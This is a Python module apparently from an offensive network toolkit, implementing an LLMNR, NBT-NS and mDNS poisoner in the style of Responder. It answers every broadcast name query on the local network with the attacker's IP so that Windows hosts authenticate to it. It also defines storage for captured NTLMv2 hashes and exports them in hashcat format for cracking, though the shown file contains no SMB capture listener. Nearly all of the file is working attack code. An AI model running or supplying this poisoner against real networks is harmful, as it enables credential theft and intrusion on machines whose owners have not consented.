"""
LLMNR / NBT-NS / mDNS Poisoner — Responder-style hash capture.

When Windows fails to resolve a hostname via DNS, it broadcasts:
  1. LLMNR  (Link-Local Multicast Name Resolution) — UDP 5355, multicast 224.0.0.252
  2. NBT-NS (NetBIOS Name Service)                 — UDP 137,  broadcast

We respond with OUR IP. Windows then initiates NTLMv2 authentication,
and we capture + log the Net-NTLMv2 hash for offline cracking.

mDNS poisoning (Bonjour/Avahi) is also supported on UDP 5353.

References:
  RFC 4795 — LLMNR
  RFC 1001/1002 — NetBIOS over TCP/IP
"""

from __future__ import annotations

import asyncio
import hashlib
import hmac
import os
import struct
import time
from typing import Dict, List, Optional, TYPE_CHECKING

from rich.console import Console
from rich.table import Table
from rich import box

if TYPE_CHECKING:
    from core.session import Session

console = Console()

LLMNR_MCAST_ADDR = "224.0.0.252"
LLMNR_PORT       = 5355
MDNS_MCAST_ADDR  = "224.0.0.251"
MDNS_PORT        = 5353
NBTNS_PORT       = 137


class CapturedHash:
    """A single captured NTLMv2 hash."""

    def __init__(
        self,
        source_ip: str,
        hostname: str,
        username: str,
        domain: str,
        hash_value: str,
        protocol: str = "NTLMv2",
    ) -> None:
        self.source_ip  = source_ip
        self.hostname   = hostname
        self.username   = username
        self.domain     = domain
        self.hash_value = hash_value
        self.protocol   = protocol
        self.timestamp  = time.time()

    def hashcat_line(self) -> str:
        """Format for hashcat -m 5600 (NTLMv2)."""
        return f"{self.username}::{self.domain}:{self.hash_value}"

    def to_dict(self) -> dict:
        return {
            "source_ip": self.source_ip,
            "hostname":  self.hostname,
            "username":  self.username,
            "domain":    self.domain,
            "hash":      self.hash_value,
            "protocol":  self.protocol,
            "timestamp": self.timestamp,
        }


class LLMNRPoisoner:
    """
    LLMNR + NBT-NS + mDNS poisoner.

    For every broadcast/multicast name-resolution request we respond
    with the attacker's IP, then log any NTLM authentication that follows.

    Architecture:
    - AsyncSniffer bridges packets → asyncio queue
    - Handler coroutine dispatches by protocol
    - Separate raw-socket NTLM capture on TCP 139/445 (SMB)
    """

    def __init__(self, session: "Session") -> None:
        self.session       = session
        self._stop_event   = asyncio.Event()
        self._packet_queue: asyncio.Queue = asyncio.Queue()
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self.captured_hashes: List[CapturedHash] = []
        self._poison_all  = True    # respond to every query
        self._targets: List[str] = []  # only poison these hostnames (if not poison_all)

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        self._loop = asyncio.get_event_loop()
        s = self.session
        iface = s.iface

        if "llmnr_nbt" not in s.attacks_run:
            s.attacks_run.append("llmnr_nbt")

        console.print(f"\n  [bold magenta]LLMNR/NBT-NS Poisoner[/bold magenta]")
        console.print(f"  Interface:   [white]{iface}[/white]")
        console.print(f"  Attacker IP: [white]{s.attacker_ip}[/white]")
        console.print(f"  Protocols:   LLMNR (UDP 5355) + NBT-NS (UDP 137) + mDNS (UDP 5353)\n")

        try:
            from scapy.all import AsyncSniffer
            bpf = "udp and (port 5355 or port 137 or port 5353)"
            self._sniffer = AsyncSniffer(
                iface=iface or None,
                filter=bpf,
                prn=self._packet_callback,
                store=False,
            )
            self._sniffer.start()
            console.print("  [green]✓ LLMNR/NBT-NS sniffer running[/green]")
            console.print("  [dim]Waiting for broadcast name queries...[/dim]\n")

            while not self._stop_event.is_set():
                try:
                    pkt = await asyncio.wait_for(self._packet_queue.get(), timeout=0.5)
                    await self._dispatch(pkt)
                except asyncio.TimeoutError:
                    pass

        finally:
            try:
                self._sniffer.stop()
            except Exception:
                pass
            self._print_capture_summary()

    async def stop(self) -> None:
        self._stop_event.set()

    # ── Dispatch ───────────────────────────────────────────────────────────

    def _packet_callback(self, pkt) -> None:
        if self._loop is None:
            return
        asyncio.run_coroutine_threadsafe(self._packet_queue.put(pkt), self._loop)

    async def _dispatch(self, pkt) -> None:
        try:
            from scapy.all import UDP, DNS, DNSQR
            if not pkt.haslayer(UDP):
                return
            sport = pkt[UDP].sport
            dport = pkt[UDP].dport
            sport = pkt["UDP"].sport  # source port of sender
            dport = pkt["UDP"].dport

            if dport == LLMNR_PORT:
                await self._handle_llmnr(pkt)
            elif dport == NBTNS_PORT:
                await self._handle_nbtns(pkt)
            elif dport == MDNS_PORT:
                await self._handle_mdns(pkt)
        except Exception:
            pass

    # ── LLMNR ──────────────────────────────────────────────────────────────

    async def _handle_llmnr(self, pkt) -> None:
        """Respond to LLMNR query with attacker IP."""
        try:
            from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send

            if not pkt.haslayer(DNS) or not pkt.haslayer(DNSQR):
                return

            dns = pkt["DNS"]
            if dns.qr != 0:  # skip responses
                return

            src_ip   = pkt["IP"].src
            hostname = dns.qd.qname.decode(errors="replace").rstrip(".")

            if not self._should_poison(hostname):
                return

            self.session.stats.llmnr_answered += 1
            console.print(
                f"  [bold magenta][LLMNR][/bold magenta] {src_ip} → '{hostname}' "
                f"→ [yellow]{self.session.attacker_ip}[/yellow]"
            )
            self.session.log_event(f"LLMNR: {src_ip} queried '{hostname}'")

            loop = asyncio.get_event_loop()
            await loop.run_in_executor(
                None, self._send_llmnr_response, pkt, hostname, src_ip
            )

        except Exception as e:
            console.print(f"  [dim]LLMNR error: {e}[/dim]")

    def _send_llmnr_response(self, pkt, hostname: str, src_ip: str) -> None:
        try:
            from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send

            dns_in = pkt["DNS"]
            response = (
                IP(dst=src_ip, src=self.session.attacker_ip)
                / UDP(dport=pkt["UDP"].sport, sport=LLMNR_PORT)
                / DNS(
                    id=dns_in.id,
                    qr=1,
                    aa=1,
                    qd=dns_in.qd,
                    an=DNSRR(
                        rrname=hostname + ".",
                        type="A",
                        ttl=30,
                        rdata=self.session.attacker_ip,
                    ),
                )
            )
            send(response, iface=self.session.iface, verbose=False)
        except Exception as e:
            console.print(f"  [dim]LLMNR send error: {e}[/dim]")

    # ── NBT-NS ─────────────────────────────────────────────────────────────

    async def _handle_nbtns(self, pkt) -> None:
        """Respond to NBT-NS query with attacker IP."""
        try:
            from scapy.all import IP, UDP, Raw, send

            raw = bytes(pkt["Raw"]) if pkt.haslayer("Raw") else b""
            if len(raw) < 12:
                return

            # NBT-NS header: transaction_id(2) + flags(2) + ...
            txid = struct.unpack(">H", raw[:2])[0]
            flags = struct.unpack(">H", raw[2:4])[0]
            if flags & 0x8000:  # QR bit set → this is a response, ignore
                return

            # Decode NetBIOS name (32-char encoded → 15-char + type)
            hostname = self._decode_netbios_name(raw)
            src_ip   = pkt["IP"].src

            if not self._should_poison(hostname):
                return

            self.session.stats.llmnr_answered += 1
            console.print(
                f"  [bold blue][NBT-NS][/bold blue] {src_ip} → '{hostname}' "
                f"→ [yellow]{self.session.attacker_ip}[/yellow]"
            )
            self.session.log_event(f"NBT-NS: {src_ip} queried '{hostname}'")

            loop = asyncio.get_event_loop()
            await loop.run_in_executor(
                None, self._send_nbtns_response, pkt, txid, hostname, src_ip
            )

        except Exception as e:
            console.print(f"  [dim]NBT-NS error: {e}[/dim]")

    def _decode_netbios_name(self, raw: bytes) -> str:
        """Extract NetBIOS name from NBT-NS query packet."""
        try:
            # Question section starts at offset 12; name starts with length byte
            offset = 12
            if offset >= len(raw):
                return "unknown"
            name_len = raw[offset]
            if name_len == 32:
                encoded = raw[offset + 1:offset + 33]
                decoded = ""
                for i in range(0, 32, 2):
                    c = ((encoded[i] - 0x41) << 4) | (encoded[i + 1] - 0x41)
                    decoded += chr(c)
                return decoded.rstrip().rstrip("\x00")
        except Exception:
            pass
        return "unknown"

    def _send_nbtns_response(self, pkt, txid: int, hostname: str, src_ip: str) -> None:
        """Build and send NBT-NS Name Query Response."""
        try:
            from scapy.all import IP, UDP, Raw, send

            attacker_bytes = bytes(map(int, self.session.attacker_ip.split(".")))

            # Encode attacker IP and hostname into NBT-NS response
            encoded_name = b""
            padded = (hostname.upper() + " " * 15)[:15] + "\x00"
            for ch in padded:
                hi = (ord(ch) >> 4) + 0x41
                lo = (ord(ch) & 0xF) + 0x41
                encoded_name += bytes([hi, lo])

            response_payload = (
                struct.pack(">H", txid)        # transaction id
                + b"\x84\x00"                  # flags: response + authoritative
                + b"\x00\x00"                  # questions
                + b"\x00\x01"                  # answers
                + b"\x00\x00"                  # authority
                + b"\x00\x00"                  # additional
                + b"\x20"                      # name length
                + encoded_name                 # encoded name (32 bytes)
                + b"\x00"                      # name terminator
                + b"\x00\x20"                  # type: NB
                + b"\x00\x01"                  # class: IN
                + b"\x00\x00\x00\x00"          # TTL: 0
                + b"\x00\x06"                  # rdlength: 6
                + b"\x00\x00"                  # flags: B-node
                + attacker_bytes               # attacker IP
            )

            pkt_response = (
                IP(dst=src_ip, src=self.session.attacker_ip)
                / UDP(dport=pkt["UDP"].sport, sport=NBTNS_PORT)
                / Raw(load=response_payload)
            )
            send(pkt_response, iface=self.session.iface, verbose=False)

        except Exception as e:
            console.print(f"  [dim]NBT-NS send error: {e}[/dim]")

    # ── mDNS ───────────────────────────────────────────────────────────────

    async def _handle_mdns(self, pkt) -> None:
        """Respond to mDNS query with attacker IP (Bonjour/Avahi poisoning)."""
        try:
            from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send

            if not pkt.haslayer(DNS) or not pkt.haslayer(DNSQR):
                return

            dns = pkt["DNS"]
            if dns.qr != 0:
                return

            src_ip   = pkt["IP"].src
            hostname = dns.qd.qname.decode(errors="replace").rstrip(".")

            if not hostname.endswith(".local"):
                return

            if not self._should_poison(hostname):
                return

            console.print(
                f"  [bold cyan][mDNS][/bold cyan] {src_ip} → '{hostname}' "
                f"→ [yellow]{self.session.attacker_ip}[/yellow]"
            )
            self.session.stats.llmnr_answered += 1

            loop = asyncio.get_event_loop()
            await loop.run_in_executor(
                None, self._send_mdns_response, pkt, hostname, src_ip
            )

        except Exception as e:
            console.print(f"  [dim]mDNS error: {e}[/dim]")

    def _send_mdns_response(self, pkt, hostname: str, src_ip: str) -> None:
        try:
            from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send

            dns_in = pkt["DNS"]
            response = (
                IP(dst=MDNS_MCAST_ADDR, src=self.session.attacker_ip)
                / UDP(dport=MDNS_PORT, sport=MDNS_PORT)
                / DNS(
                    id=0,
                    qr=1,
                    aa=1,
                    qd=None,
                    an=DNSRR(
                        rrname=hostname + ".",
                        type="A",
                        ttl=120,
                        rdata=self.session.attacker_ip,
                    ),
                )
            )
            send(response, iface=self.session.iface, verbose=False)
        except Exception as e:
            console.print(f"  [dim]mDNS send error: {e}[/dim]")

    # ── Helpers ────────────────────────────────────────────────────────────

    def _should_poison(self, hostname: str) -> bool:
        if self._poison_all:
            return True
        hn_lower = hostname.lower()
        return any(t.lower() in hn_lower for t in self._targets)

    def _print_capture_summary(self) -> None:
        console.print(
            f"\n  [cyan]LLMNR/NBT-NS session complete — "
            f"{self.session.stats.llmnr_answered} queries answered[/cyan]"
        )
        if self.captured_hashes:
            t = Table("Source IP", "User", "Domain", "Protocol", box=box.SIMPLE)
            for h in self.captured_hashes:
                t.add_row(h.source_ip, h.username, h.domain, h.protocol)
            console.print(t)

    def export_hashes(self, path: str) -> None:
        """Write all captured hashes to a file in hashcat format."""
        with open(path, "w") as f:
            for h in self.captured_hashes:
                f.write(h.hashcat_line() + "\n")
        console.print(f"  [green]✓ Hashes saved to {path}[/green]")
